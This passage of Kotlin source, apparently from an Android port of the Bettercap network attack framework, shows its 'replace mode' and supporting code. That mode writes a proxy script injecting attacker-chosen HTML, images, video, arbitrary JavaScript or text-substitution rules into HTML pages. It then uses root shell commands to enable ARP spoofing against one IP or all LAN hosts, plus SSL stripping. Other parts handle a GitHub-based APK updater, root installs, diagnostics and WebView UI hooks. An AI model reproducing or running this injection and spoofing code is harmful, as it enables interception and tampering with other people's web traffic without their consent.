              var PAIRS = [];
              try { PAIRS = JSON.parse($pairsLit); } catch(e) { PAIRS = []; }
              var RES = [];
              for (var i = 0; i < PAIRS.length; i++) {
                var orig = PAIRS[i][0];
                var repl = PAIRS[i][1];
                if (!orig) continue;
                var re = null;
                try {
                  re = new RegExp(orig, 'g');
                } catch(e2) {
                  re = null;
                }
                RES.push({ orig: orig, repl: repl, re: re });
              }
              function applyRules(str){
                if (!str) return str;
                var out = str;
                for (var i = 0; i < RES.length; i++) {
                  var r = RES[i];
                  try {
                    if (r.re) {
                      out = out.replace(r.re, r.repl);
                    } else {
                      out = out.split(r.orig).join(r.repl);
                    }
                  } catch(e) {}
                }
                return out;
              }
              function walk(n){
                if (!n) return;
                if (n.nodeType === 3) {
                  var v = n.nodeValue;
                  if (v) {
                    var nv = applyRules(v);
                    if (nv !== v) n.nodeValue = nv;
                  }
                } else if (n.nodeType === 1) {
                  var t = n.nodeName;
                  if (t === 'SCRIPT' || t === 'STYLE' || t === 'NOSCRIPT' || t === 'TEXTAREA') return;
                  for (var j = 0; j < n.childNodes.length; j++) walk(n.childNodes[j]);
                }
              }
              function run(){
                walk(document.body || document.documentElement);
                if (document.title) {
                  var nt = applyRules(document.title);
                  if (nt !== document.title) document.title = nt;
                }
              }
              if (document.readyState === 'loading') {
                document.addEventListener('DOMContentLoaded', run);
              } else { run(); }
              window.addEventListener('load', run);
              setInterval(run, 1500);
            })();
        """.trimIndent()
        return "<script>\n" + sanitizeInlineScript(js) + "\n</script>"
    }

    private fun activateReplaceMode(mode: String, targetIp: String?) {
        try {
            if (!startReplacementServerIfNeeded()) {
                throw RuntimeException("Nao foi possivel iniciar servidor de midia")
            }
            val ip = getLocalIpAddress()
            if (ip == "127.0.0.1") {
                Log.w(TAG, "IP local nao detectado (127.0.0.1); midia pode nao carregar no alvo")
            }
            val baseUrl = "http://$ip:$mediaServerPort"
            val injectHtml: String = when (mode) {
                "image" -> {
                    val fn = prefs.getString("img_file", "") ?: ""
                    if (fn.isEmpty() || !File(replaceDir, fn).exists()) {
                        throw RuntimeException("Escolha uma imagem primeiro")
                    }
                    buildImageInjectHtml("$baseUrl/$fn")
                }
                "video" -> {
                    val fn = prefs.getString("vid_file", "") ?: ""
                    if (fn.isEmpty() || !File(replaceDir, fn).exists()) {
                        throw RuntimeException("Escolha um video primeiro")
                    }
                    buildVideoInjectHtml("$baseUrl/$fn")
                }
                "script" -> {
                    val f = File(replaceDir, "repl_script.js")
                    if (!f.exists()) throw RuntimeException("Escolha ou digite um script JS")
                    val code = f.readText(Charsets.UTF_8)
                    "<script>\n" + sanitizeInlineScript(code) + "\n</script>"
                }
                "custom" -> {
                    val pairs = prefs.getString("custom_pairs", "") ?: ""
                    if (pairs.isEmpty() || pairs == "[]") throw RuntimeException("Filtro personalizado vazio")
                    buildCustomFilterInjectHtml(pairs)
                }
                else -> throw RuntimeException("Modo invalido")
            }

            val injectLiteral = JSONObject.quote(injectHtml)
                .replace("\u2028", "\\u2028")
                .replace("\u2029", "\\u2029")

            val proxyScript = """
                function onRequest(req, res) {
                    try {
                        if (req.Headers) {
                            for (var k in req.Headers) {
                                if (k) {
                                    var lk = k.toLowerCase();
                                    if (lk === 'accept-encoding' || lk === 'if-modified-since' || lk === 'if-none-match') {
                                        delete req.Headers[k];
                                    }
                                }
                            }
                            req.Headers['Accept-Encoding'] = 'identity';
                        }
                    } catch (e) {}
                }
                var __BC_INJECT = $injectLiteral;
                function onResponse(req, res) {
                    try {
                        var ct = res.ContentType || '';
                        if (ct.indexOf('text/html') === -1) return;
                        var body = res.ReadBody();
                        if (!body) return;
                        var low = body.toLowerCase();
                        var pos = low.lastIndexOf('</body>');
                        if (pos !== -1) {
                            body = body.substring(0, pos) + __BC_INJECT + body.substring(pos);
                        } else {
                            var pos2 = low.lastIndexOf('</html>');
                            if (pos2 !== -1) {
                                body = body.substring(0, pos2) + __BC_INJECT + body.substring(pos2);
                            } else {
                                body = body + __BC_INJECT;
                            }
                        }
                        res.Body = body;
                        if (res.Headers) {
                            for (var k2 in res.Headers) {
                                if (k2) {
                                    var lk2 = k2.toLowerCase();
                                    if (lk2 === 'content-length' || lk2 === 'content-encoding' || lk2 === 'transfer-encoding') {
                                        delete res.Headers[k2];
                                    }
                                }
                            }
                        }
                    } catch (e2) {}
                }
            """.trimIndent()

            val scriptFile = File(cacheDir, "replace.js")
            scriptFile.writeText(proxyScript, Charsets.UTF_8)

            val cpRes = trySuCommand(
                "mkdir -p /data/local/tmp && cp \"${scriptFile.absolutePath}\" /data/local/tmp/replace.js && chmod 644 /data/local/tmp/replace.js"
            )
            if (!cpRes.ok) {
                throw RuntimeException("Falha ao copiar replace.js: ${cpRes.output.trim()}")
            }

            if (targetIp != null && targetIp.isNotEmpty()) {
                sendBettercapCommand("set arp.spoof.targets $targetIp")
            } else {
                sendBettercapCommand("set arp.spoof.targets")
            }
            sendBettercapCommand("set http.proxy.script /data/local/tmp/replace.js")
            sendBettercapCommand("set http.proxy.sslstrip true")
            sendBettercapCommand("set http.proxy.redirect true")
            sendBettercapCommand("arp.spoof on")
            sendBettercapCommand("http.proxy off")
            sendBettercapCommand("http.proxy on")

            replaceActive = true
            replaceMode = mode
            prefs.edit().putBoolean("active", true).putString("mode", mode).apply()
            val tLabel = if (targetIp != null) targetIp else "todos"
            Log.i(TAG, "Replace mode ativado: $mode (target=$tLabel, ip=$ip port=$mediaServerPort)")
            runOnUiThread {
                updateReplaceButtonStateJs()
                Toast.makeText(this, "Ativado: $mode (alvo: $tLabel)", Toast.LENGTH_SHORT).show()
            }
        } catch (t: Throwable) {
            Log.e(TAG, "Erro activateReplaceMode($mode)", t)
            runOnUiThread {
                Toast.makeText(this, "Erro ao ativar substituicao: ${t.message}", Toast.LENGTH_LONG).show()
            }
        }
    }

    private fun deactivateReplace() {
        Thread {
            try {
                sendBettercapCommand("http.proxy off")
                sendBettercapCommand("arp.spoof off")
            } catch (t: Throwable) {
                Log.w(TAG, "Erro ao desativar replace: ${t.message}")
            }
            replaceActive = false
            replaceMode = ""
            prefs.edit().putBoolean("active", false).putString("mode", "").apply()
            runOnUiThread {
                updateReplaceButtonStateJs()
                Toast.makeText(this, "Substituicao desativada", Toast.LENGTH_SHORT).show()
            }
        }.start()
    }

    private fun sendBettercapCommand(cmd: String): Boolean {
        return try {
            val url = URL("http://127.0.0.1:$API_PORT/api/session")
            val conn = (url.openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 5000
                readTimeout = 10000
                setRequestProperty("Content-Type", "application/json")
                setRequestProperty(
                    "Authorization",
                    "Basic " + Base64.encodeToString("user:pass".toByteArray(), Base64.NO_WRAP)
                )
            }
            val body = JSONObject().put("cmd", cmd).toString()
            conn.outputStream.use { it.write(body.toByteArray(Charsets.UTF_8)) }
            val code = conn.responseCode
            conn.disconnect()
            code in 200..299
        } catch (t: Throwable) {
            Log.w(TAG, "sendBettercapCommand falhou ($cmd): ${t.message}")
            false
        }
    }

    private fun updateReplaceButtonStateJs() {
        try {
            val activeJs = if (replaceActive) "true" else "false"
            webView.evaluateJavascript(
                "if(window.setReplaceButtonActive){window.setReplaceButtonActive($activeJs);}",
                null
            )
        } catch (_: Throwable) {}
    }

    private fun createUpdateDialog(): AlertDialog {
        val density = resources.displayMetrics.density
        val padH = (24 * density).toInt()
        val padV = (16 * density).toInt()

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(padH, padV, padH, padV)
        }

        updateStatusText = TextView(this).apply {
            text = "Consultando GitHub..."
            textSize = 14f
        }

        updateProgressBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progress = 0
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply {
                topMargin = (16 * density).toInt()
            }
        }

        layout.addView(updateStatusText)
        layout.addView(updateProgressBar)

        val builder = AlertDialog.Builder(this)
            .setTitle("Atualizacao de APK")
            .setView(layout)
            .setCancelable(false)
            .setPositiveButton("OK", null)

        val dialog = builder.create()
        dialog.setOnShowListener {
            val ok = dialog.getButton(DialogInterface.BUTTON_POSITIVE)
            if (ok != null) {
                ok.isEnabled = false
                ok.setOnClickListener { dialog.dismiss() }
            }
        }
        updateDialog = dialog
        return dialog
    }

    private fun updateDialogUi(
        percent: Int?,
        message: String,
        enableOk: Boolean = false,
        indeterminate: Boolean = false
    ) {
        runOnUiThread {
            if (isFinishing || isDestroyed) return@runOnUiThread
            val dialog = updateDialog ?: return@runOnUiThread
            if (!dialog.isShowing) {
                try {
                    dialog.show()
                } catch (_: Throwable) {
                    return@runOnUiThread
                }
            }
            updateStatusText?.text = message
            updateProgressBar?.apply {
                isIndeterminate = indeterminate
                if (!indeterminate && percent != null) {
                    progress = percent.coerceIn(0, 100)
                }
            }
            val ok = dialog.getButton(DialogInterface.BUTTON_POSITIVE)
            if (ok != null) {
                ok.isEnabled = enableOk
            }
            if (enableOk) {
                dialog.setCancelable(true)
            }
        }
    }

    private fun launchSystemInstaller(apkFile: File) {
        runOnUiThread {
            try {
                val uri: Uri = FileProvider.getUriForFile(
                    this,
                    "$packageName.fileprovider",
                    apkFile
                )
                val intent = Intent(Intent.ACTION_VIEW).apply {
                    setDataAndType(uri, "application/vnd.android.package-archive")
                    addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivity(intent)
                updateDialogUi(
                    100,
                    "Instalador do Android aberto.\nConfirme a instalacao na tela.",
                    enableOk = true,
                    indeterminate = false
                )
            } catch (t: Throwable) {
                updateDialogUi(
                    null,
                    "Falha ao abrir instalador:\n${t.message ?: "Erro desconhecido"}",
                    enableOk = true,
                    indeterminate = false
                )
            }
        }
    }

    private fun performApkUpdateCheck() {
        try {
            updateDialogUi(null, "Consultando GitHub (releases/latest)...", indeterminate = true)

            val apiUrl = URL("https://api.github.com/repos/fabinhojcr/bettercap/releases/latest")
            val conn = (apiUrl.openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"
                setRequestProperty("User-Agent", "BettercapAndroidPort")
                setRequestProperty("Accept", "application/vnd.github+json")
                connectTimeout = 15000
                readTimeout = 20000
            }
            val code = conn.responseCode
            val body = (if (code in 200..299) conn.inputStream else conn.errorStream)
                ?.bufferedReader()?.use { it.readText() } ?: ""
            conn.disconnect()

            if (code !in 200..299) {
                throw RuntimeException("GitHub API HTTP $code")
            }

            val json = JSONObject(body)
            val tagName = json.optString("tag_name", "")
            val releaseName = json.optString("name", "")
            val assets = json.optJSONArray("assets")
            var downloadUrl = ""
            var fileName = ""
            if (assets != null) {
                for (i in 0 until assets.length()) {
                    val a = assets.getJSONObject(i)
                    val name = a.optString("name", "")
                    if (name.endsWith(".apk")) {
                        downloadUrl = a.optString("browser_download_url", "")
                        fileName = name
                        break
                    }
                }
            }
            if (downloadUrl.isEmpty()) {
                throw RuntimeException("Nenhum APK encontrado na release '$tagName'")
            }

            val regex = Regex("(\\d+)")
            val remoteBuildFromName = regex.find(releaseName)?.groupValues?.get(1)?.toLongOrNull() ?: 0L
            val remoteBuildFromTag = regex.find(tagName)?.groupValues?.get(1)?.toLongOrNull() ?: 0L
            val remoteBuild = if (remoteBuildFromName > 0) remoteBuildFromName else remoteBuildFromTag

            val pInfo = packageManager.getPackageInfo(packageName, 0)
            val currentCode = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                pInfo.longVersionCode
            } else {
                @Suppress("DEPRECATION")
                pInfo.versionCode.toLong()
            }

            updateDialogUi(
                null,
                "Instalado: build $currentCode\nGitHub: $remoteBuild ($releaseName)\nVerificando atualizacoes...",
                indeterminate = true
            )

            if (remoteBuild > 0L && remoteBuild <= currentCode) {
                updateDialogUi(
                    100,
                    "Sem atualizacoes.\nInstalado: build $currentCode\nGitHub: $remoteBuild ($releaseName)",
                    enableOk = true,
                    indeterminate = false
                )
                return
            }

            updateDialogUi(0, "Baixando $releaseName ($fileName)...", indeterminate = true)

            val apkFile = File(filesDir, "update.apk")
            if (apkFile.exists()) apkFile.delete()

            val dlConn = (URL(downloadUrl).openConnection() as HttpURLConnection).apply {
                requestMethod = "GET"
                setRequestProperty("User-Agent", "BettercapAndroidPort")
                connectTimeout = 20000
                readTimeout = 120000
                instanceFollowRedirects = true
            }

            dlConn.inputStream.use { inp ->
                FileOutputStream(apkFile).use { out ->
                    val totalBytes = dlConn.contentLengthLong
                    val buf = ByteArray(64 * 1024)
                    var downloaded = 0L
                    var lastUpdateTime = 0L
                    var lastPercent = -1

                    while (true) {
                        val n = inp.read(buf)
                        if (n <= 0) break
                        out.write(buf, 0, n)
                        downloaded += n

                        val now = System.currentTimeMillis()
                        if (totalBytes > 0) {
                            val percent = ((downloaded * 100) / totalBytes).toInt().coerceIn(0, 100)
                            if (percent != lastPercent && (now - lastUpdateTime >= 150 || percent == 100)) {
                                lastPercent = percent
                                lastUpdateTime = now
                                val dlMb = downloaded / (1024.0 * 1024.0)
                                val totMb = totalBytes / (1024.0 * 1024.0)
                                val msg = String.format(
                                    Locale.getDefault(),
                                    "Baixando %s...\n%.1f MB / %.1f MB (%d%%)",
                                    releaseName, dlMb, totMb, percent
                                )
                                updateDialogUi(percent, msg, indeterminate = false)
                            }
                        } else {
                            if (now - lastUpdateTime >= 250) {
                                lastUpdateTime = now
                                val dlMb = downloaded / (1024.0 * 1024.0)
                                val msg = String.format(
                                    Locale.getDefault(),
                                    "Baixando %s...\n%.1f MB baixados",
                                    releaseName, dlMb
                                )
                                updateDialogUi(null, msg, indeterminate = true)
                            }
                        }
                    }

                    if (totalBytes > 0 && lastPercent < 100) {
                        updateDialogUi(100, "Download concluido.", indeterminate = false)
                    }
                }
            }
            dlConn.disconnect()

            updateDialogUi(
                100,
                "Download concluido.\nPreparando instalacao...",
                enableOk = false,
                indeterminate = false
            )

            val rootOk = trySuCommand("id").ok
            if (rootOk) {
                updateDialogUi(
                    null,
                    "Instalando via root (pm install -r)...",
                    enableOk = false,
                    indeterminate = true
                )
                val res = trySuCommand(
                    "cp \"${apkFile.absolutePath}\" /data/local/tmp/update.apk && " +
                    "chmod 644 /data/local/tmp/update.apk && " +
                    "pm install -r /data/local/tmp/update.apk"
                )
                if (res.ok) {
                    val outTrim = res.output.trim()
                    val extra = if (outTrim.isNotEmpty()) "\n$outTrim" else ""
                    updateDialogUi(
                        100,
                        "Instalacao concluida via root!$extra\nFeche e abra o app para usar a nova versao.",
                        enableOk = true,
                        indeterminate = false
                    )
                } else {
                    updateDialogUi(
                        null,
                        "Falha ao instalar via root:\n${res.output.trim().take(300)}\nAbrindo instalador do Android...",
                        enableOk = false,
                        indeterminate = false
                    )
                    launchSystemInstaller(apkFile)
                }
            } else {
                updateDialogUi(
                    100,
                    "Download concluido.\nAbrindo instalador do Android...",
                    enableOk = false,
                    indeterminate = false
                )
                launchSystemInstaller(apkFile)
            }
        } catch (t: Throwable) {
            Log.e(TAG, "Erro na atualizacao APK", t)
            updateDialogUi(
                null,
                "Erro ao verificar/baixar atualizacao:\n${t.message ?: "Erro desconhecido"}",
                enableOk = true,
                indeterminate = false
            )
        } finally {
            updateInProgress = false
        }
    }

    data class SuResult(val ok: Boolean, val binary: String, val exit: Int, val output: String)

    private fun trySuCommand(cmd: String): SuResult {
        val candidates = listOf(
            "/system/bin/su",
            "/system/xbin/su",
            "/sbin/su",
            "/su/bin/su",
            "/debug_ramdisk/su",
            "su"
        )
        var last = SuResult(false, "", -1, "nenhum su encontrado")
        for (bin in candidates) {
            try {
                val proc = ProcessBuilder(bin, "-c", cmd)
                    .redirectErrorStream(true)
                    .start()
                val out = proc.inputStream.bufferedReader().readText()
                val exit = proc.waitFor()
                last = SuResult(exit == 0, bin, exit, out)
                if (exit == 0) return last
            } catch (_: Throwable) {
            }
        }
        return last
    }

    private fun collectDiagnostics(): String {
        val sb = StringBuilder()
        sb.appendLine("== DISPOSITIVO ==")
        sb.appendLine("ABIs: " + Build.SUPPORTED_ABIS.joinToString())
        sb.appendLine("Android: " + Build.VERSION.RELEASE + " (SDK " + Build.VERSION.SDK_INT + ")")
        sb.appendLine("IP local: " + getLocalIpAddress())
        sb.appendLine("Media server port: " + mediaServerPort)

        sb.appendLine()
        sb.appendLine("== TESTE DE SU ==")
        val idRes = trySuCommand("id")
        sb.appendLine("binario usado: " + idRes.binary)
        sb.appendLine("exit: " + idRes.exit)
        sb.appendLine("saida: " + idRes.output.trim())

        sb.appendLine()
        sb.appendLine("== COMANDO DIAGNOSTICO ==")
        val diagCmd = "echo '--- id ---'; id; " +
                "echo '--- uname ---'; uname -a; " +
                "echo '--- mount local/tmp ---'; mount | grep local/tmp; " +
                "echo '--- ls bettercap ---'; ls -la /data/local/tmp/bettercap 2>&1; " +
                "echo '--- ls replace.js ---'; ls -la /data/local/tmp/replace.js 2>&1; " +
                "echo '--- bettercap -version ---'; /data/local/tmp/bettercap -version 2>&1; " +
                "echo '--- ps ---'; ps -A | grep bettercap 2>&1 || echo sem_processo; " +
                "echo '--- log tail ---'; tail -n 40 /data/local/tmp/bettercap.log 2>&1 || echo sem_log"
        val diagRes = trySuCommand(diagCmd)
        sb.appendLine("binario: " + diagRes.binary + " exit: " + diagRes.exit)
        sb.appendLine(diagRes.output.trim())

        if (lastStartupError.isNotEmpty()) {
            sb.appendLine()
            sb.appendLine("== ULTIMO ERRO DO APP ==")
            sb.appendLine(lastStartupError)
        }
        return sb.toString()
    }

    override fun onDestroy() {
        try { updateDialog?.dismiss() } catch (_: Throwable) {}
        if (!isChangingConfigurations) {
            stopBettercap()
            try { previewServer?.stop() } catch (_: Throwable) {}
            try { mockApiServer?.stop() } catch (_: Throwable) {}
            try { mediaServer?.stop() } catch (_: Throwable) {}
        }
        super.onDestroy()
    }

    private fun stopBettercap() {
        trySuCommand("pkill bettercap 2>&1 || killall bettercap 2>&1 || true")
    }

    private fun closeAndExit() {
        stopBettercap()
        try { previewServer?.stop() } catch (_: Throwable) {}
        try { mockApiServer?.stop() } catch (_: Throwable) {}
        try { mediaServer?.stop() } catch (_: Throwable) {}
        finish()
    }

    private fun showCloseConfirmation() {
        AlertDialog.Builder(this)
            .setTitle("Fechar Bettercap?")
            .setMessage("O motor Bettercap sera encerrado e o app fechado.")
            .setPositiveButton("Fechar") { _, _ -> closeAndExit() }
            .setNegativeButton("Cancelar", null)
            .show()
    }

    private fun injectHydraHooks() {
        val initialActive = if (replaceActive) "true" else "false"
        val js = """
            (function(){
                window.setReplaceButtonActive = function(active) {
                    var li = document.getElementById('bc-btn-replace-li');
                    if (!li) return;
                    var a = li.querySelector('a');
                    if (!a) return;
                    a.setAttribute('data-state', active ? 'on' : 'off');
                    if (active) {
                        if (a.classList) a.classList.add('bc-extra-on');
                    } else {
                        if (a.classList) a.classList.remove('bc-extra-on');
                    }
                };
                if (document.getElementById('android-close-btn') === null) {
                    var btn=document.createElement('button');
                    btn.id='android-close-btn';
                    btn.textContent='\u2715';
                    btn.title='Fechar app';
                    btn.style.cssText='position:fixed;bottom:12px;right:12px;z-index:2147483647;width:44px;height:44px;border-radius:50%;background:rgba(200,50,50,0.9);color:#fff;border:none;font-size:20px;font-weight:bold;box-shadow:0 2px 8px rgba(0,0,0,0.5);cursor:pointer;opacity:0.85;';
                    btn.onclick=function(){ Android.closeApp(); };
                    document.body.appendChild(btn);
                }
                if (window.__bcUpdateHooked) return;
                window.__bcUpdateHooked = true;
                var origOpen = XMLHttpRequest.prototype.open;
                var origSend = XMLHttpRequest.prototype.send;
                XMLHttpRequest.prototype.open = function(method, url) {
                    this.__bcMethod = method;
                    this.__bcUrl = url;
                    return origOpen.apply(this, arguments);
                };
                XMLHttpRequest.prototype.send = function(body) {
                    try {
                        if (this.__bcMethod && String(this.__bcMethod).toUpperCase() === 'POST'
                            && this.__bcUrl && String(this.__bcUrl).indexOf('/api/session') !== -1
                            && body && String(body).indexOf('update.check') !== -1) {
                            if (window.Android && Android.checkForApkUpdate) {
                                Android.checkForApkUpdate();
                            }
                        }
                    } catch(e) {}
                    return origSend.apply(this, arguments);
                };
                if (window.fetch) {
                    var origFetch = window.fetch;
                    window.fetch = function(input, init) {
                        try {
                            var url = typeof input === 'string' ? input : (input && input.url) || '';
                            var body = init && init.body ? String(init.body) : '';
                            if (url.indexOf('/api/session') !== -1 && body.indexOf('update.check') !== -1) {
                                if (window.Android && Android.checkForApkUpdate) {
                                    Android.checkForApkUpdate();
                                }
                            }
                        } catch(e) {}
                        return origFetch.apply(this, arguments);
                    };
                }

                function sendCommand(cmd) {
                    var auth = 'Basic ' + btoa('user:pass');
                    fetch('http://127.0.0.1:8081/api/session', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                            'Authorization': auth
                        },
                        body: JSON.stringify({ cmd: cmd })
                    }).then(function(r){ return r.text(); })
                      .then(function(t){ console.log('CMD: ' + t); })
                      .catch(function(e){ console.error('CMD erro: ' + e); });
                }

                function injectStyle() {
                    if (document.getElementById('bc-extra-style')) return;
                    var st = document.createElement('style');
                    st.id = 'bc-extra-style';
                    st.textContent =
                        '.bc-extra-on { color: #4da6ff !important; } ' +
                        '.bc-extra-on i { color: #4da6ff !important; } ' +
                        'ui-main-header ul.navbar-nav { flex-wrap: wrap !important; } ' +
                        'ui-main-header ul.navbar-nav li.nav-item { position: relative !important; } ' +
                        'ui-main-header ul.navbar-nav li.nav-item > a.nav-link { ' +
                        '  display: flex !important; flex-direction: column !important; ' +
                        '  align-items: center !important; justify-content: flex-start !important; ' +
                        '  text-align: center !important; padding: 4px 5px !important; ' +
                        '  min-width: 50px !important; height: auto !important; line-height: 1.15 !important; ' +
                        '} ' +
                        'ui-main-header ul.navbar-nav li.nav-item > a.nav-link > i { ' +
                        '  margin: 0 0 3px 0 !important; font-size: 18px !important; display: inline-block !important; ' +
                        '} ' +
                        'ui-main-header ul.navbar-nav li.nav-item > a.nav-link .nav-text { ' +
                        '  display: block !important; visibility: visible !important; opacity: 1 !important; ' +
                        '  font-size: 10px !important; line-height: 1.1 !important; color: inherit !important; ' +
                        '  margin: 0 !important; padding: 0 !important; white-space: nowrap !important; ' +
                        '}';
                    document.head.appendChild(st);
                }

                function removeOldExtras() {
                    var oldSpan = document.getElementById('bc-extra-buttons');
                    if (oldSpan && oldSpan.parentNode) oldSpan.parentNode.removeChild(oldSpan);
                    var olds = document.querySelectorAll('li[data-bc-extra]');
                    for (var i = 0; i < olds.length; i++) {
                        if (olds[i].getAttribute('data-bc-extra') !== 'v5') {
                            if (olds[i].parentNode) olds[i].parentNode.removeChild(olds[i]);
                        }
                    }
                }

                function findTargetNav(header) {
                    var navs = header.querySelectorAll('ul.navbar-nav');
                    var best = null;
                    for (var i = 0; i < navs.length; i++) {
                        if ((navs[i].textContent || '').indexOf('Advanced') !== -1 ||
                            (navs[i].innerHTML || '').indexOf('fa-cogs') !== -1 ||
                            (navs[i].innerHTML || '').indexOf('fa-cog') !== -1) {
                            return navs[i];
                        }
                        if (!best || navs[i].querySelectorAll('li').length > best.querySelectorAll('li').length) {
                            best = navs[i];
                        }
                    }
                    return best;
                }

                function findAdvancedLi(nav) {
                    var lis = nav.querySelectorAll('li');
                    for (var i = 0; i < lis.length; i++) {
                        var t = (lis[i].textContent || '').trim();
                        var html = lis[i].innerHTML || '';
                        if (t.indexOf('Advanced') !== -1 || html.indexOf('fa-cog') !== -1) return lis[i];
                    }
                    return null;
                }

                function getLiLabel(li) {
                    var a = li.querySelector('a') || li;
                    var nt = a.querySelector('.nav-text');
                    if (nt && (nt.textContent || '').trim().length > 0) return (nt.textContent || '').trim();
                    var spans = a.querySelectorAll('span');
                    for (var i = 0; i < spans.length; i++) {
                        var sp = spans[i];
                        if (sp.className && String(sp.className).indexOf('badge') !== -1) continue;
                        if (sp.querySelector('i')) continue;
                        var t = (sp.textContent || '').trim();
                        if (t) return t;
                    }
                    var clone = li.cloneNode(true);
                    var badges = clone.querySelectorAll('.badge, .badge-pill, [class*="badge"]');
                    for (var b = 0; b < badges.length; b++) {
                        if (badges[b].parentNode) badges[b].parentNode.removeChild(badges[b]);
                    }
                    var icons = clone.querySelectorAll('i');
                    for (var j = 0; j < icons.length; j++) {
                        if (icons[j].parentNode) icons[j].parentNode.removeChild(icons[j]);
                    }
                    return (clone.textContent || '').trim();
                }

                function findSampleLi(nav, advancedLi) {
                    var preferred = ['Events', 'LAN', 'Caplets', 'GPS', 'CAN', 'WiFi'];
                    var lis = nav.querySelectorAll('li');
                    for (var p = 0; p < preferred.length; p++) {
                        for (var i = 0; i < lis.length; i++) {
                            if (lis[i] === advancedLi) continue;
                            if (getLiLabel(lis[i]) === preferred[p] && lis[i].querySelector('a')) {
                                return lis[i];
                            }
                        }
                    }
                    for (var j = 0; j < lis.length; j++) {
                        if (lis[j] === advancedLi) continue;
                        var txt = getLiLabel(lis[j]);
                        var html = lis[j].innerHTML || '';
                        if (lis[j].querySelector('a') && txt !== 'Advanced' && txt !== 'Logout') {
                            return lis[j];
                        }
                        if (lis[j].querySelector('a') && html.indexOf('fa-') !== -1 && html.indexOf('fa-cog') === -1 && html.indexOf('fa-sign-out') === -1) {
                            return lis[j];
                        }
                    }
                    return null;
                }

                function iconPrefixFrom(iconEl) {
                    var prefix = 'fa';
                    if (!iconEl || !iconEl.className) return prefix;
                    var cls = ' ' + iconEl.className + ' ';
                    if (cls.indexOf(' fa-solid ') !== -1) return 'fa-solid';
                    if (cls.indexOf(' fa-regular ') !== -1) return 'fa-regular';
                    if (cls.indexOf(' fa-brands ') !== -1) return 'fa-brands';
                    if (cls.indexOf(' fas ') !== -1) return 'fas';
                    if (cls.indexOf(' far ') !== -1) return 'far';
                    if (cls.indexOf(' fab ') !== -1) return 'fab';
                    if (cls.indexOf(' fal ') !== -1) return 'fal';
                    if (cls.indexOf(' fa ') !== -1) return 'fa';
                    if (cls.indexOf('fas') !== -1) return 'fas';
                    if (cls.indexOf('far') !== -1) return 'far';
                    if (cls.indexOf('fa-') !== -1) return 'fa';
                    return prefix;
                }

                function replaceIcon(a, prefix, iconClass) {
                    var icon = a.querySelector('i');
                    if (!icon) {
                        icon = document.createElement('i');
                        a.insertBefore(icon, a.firstChild);
                    }
                    var keep = [];
                    var classes = (icon.className || '').split(/\s+/);
                    for (var i = 0; i < classes.length; i++) {
                        var c = classes[i];
                        if (!c) continue;
                        if (c === 'fa' || c === 'fas' || c === 'far' || c === 'fal' || c === 'fab' ||
                            c === 'fa-solid' || c === 'fa-regular' || c === 'fa-brands' ||
                            c === 'fa-light' || c === 'fa-thin' || c === 'fa-duotone') continue;
                        if (c === 'fa-fw' || c === 'fa-2x' || c === 'fa-3x' || c === 'fa-4x' || c === 'fa-5x' ||
                            c === 'fa-spin' || c === 'fa-pulse' || c === 'fa-border' || c === 'fa-inverse' ||
                            c === 'fa-stack' || c === 'fa-li' || c === 'fa-ul' ||
                            c.indexOf('fa-rotate-') === 0 || c.indexOf('fa-flip-') === 0 || c.indexOf('fa-pull-') === 0) {
                            keep.push(c);
                        } else if (c.indexOf('fa-') === 0) {
                            // descarta o glifo antigo
                        } else {
                            keep.push(c);
                        }
                    }
                    icon.className = [prefix, iconClass].concat(keep).join(' ');
                }

                function replaceLabel(a, text) {
                    var labels = a.querySelectorAll('.nav-text');
                    var label = labels.length > 0 ? labels[0] : null;
                    if (!label) {
                        var spans = a.querySelectorAll('span');
                        for (var i = 0; i < spans.length; i++) {
                            var sp = spans[i];
                            if (sp.className && String(sp.className).indexOf('badge') !== -1) continue;
                            if (sp.querySelector('i')) continue;
                            if ((sp.textContent || '').trim().length > 0) {
                                label = sp;
                                break;
                            }
                        }
                    }
                    if (!label) {
                        var divs = a.querySelectorAll('div');
                        for (var d = 0; d < divs.length; d++) {
                            if ((divs[d].textContent || '').trim().length > 0) {
                                label = divs[d];
                                break;
                            }
                        }
                    }
                    if (!label) {
                        label = document.createElement('span');
                        label.className = 'nav-text';
                        a.appendChild(label);
                        var childNodes = Array.prototype.slice.call(a.childNodes);
                        for (var c = 0; c < childNodes.length; c++) {
                            var node = childNodes[c];
                            if (node.nodeType === 3 && node.nodeValue && node.nodeValue.trim().length > 0) {
                                a.removeChild(node);
                            }
                        }
                    }
                    label.className = (label.className ? label.className + ' ' : '') + 'nav-text';
                    label.textContent = text;
                    label.style.display = 'block';
                }

                function removeBadges(li) {
                    var badges = li.querySelectorAll('.badge, .badge-pill, [class*="badge"]');
                    for (var i = 0; i < badges.length; i++) {
                        if (badges[i].parentNode) badges[i].parentNode.removeChild(badges[i]);
                    }
                }

                var nativeLabelMap = {
                    'fa-terminal': 'Events',
                    'fa-sitemap': 'LAN',
                    'fa-network-wired': 'LAN',
                    'fa-wifi': 'WiFi',
                    'fa-bluetooth': 'BLE',
                    'fa-bluetooth-b': 'BLE',
                    'fa-keyboard': 'HID',
                    'fa-car': 'CAN',
                    'fa-globe': 'GPS',
                    'fa-satellite': 'GPS',
                    'fa-scroll': 'Caplets',
                    'fa-file': 'Caplets',
                    'fa-file-alt': 'Caplets',
                    'fa-cogs': 'Advanced',
                    'fa-cog': 'Advanced',
                    'fa-sign-out-alt': 'Logout',
                    'fa-sign-out': 'Logout'
                };

                function labelFromIcon(li) {
                    var icon = li.querySelector('i');
                    if (!icon) return '';
                    var classes = (icon.className || '').split(/\s+/);
                    for (var i = 0; i < classes.length; i++) {
                        var c = classes[i];
                        if (nativeLabelMap[c]) return nativeLabelMap[c];
                        for (var key in nativeLabelMap) {
                            if (c.indexOf(key) === 0) return nativeLabelMap[key];
                        }
                    }
                    return '';
                }

                function ensureAllLabels() {
                    var header = document.querySelector('ui-main-header');
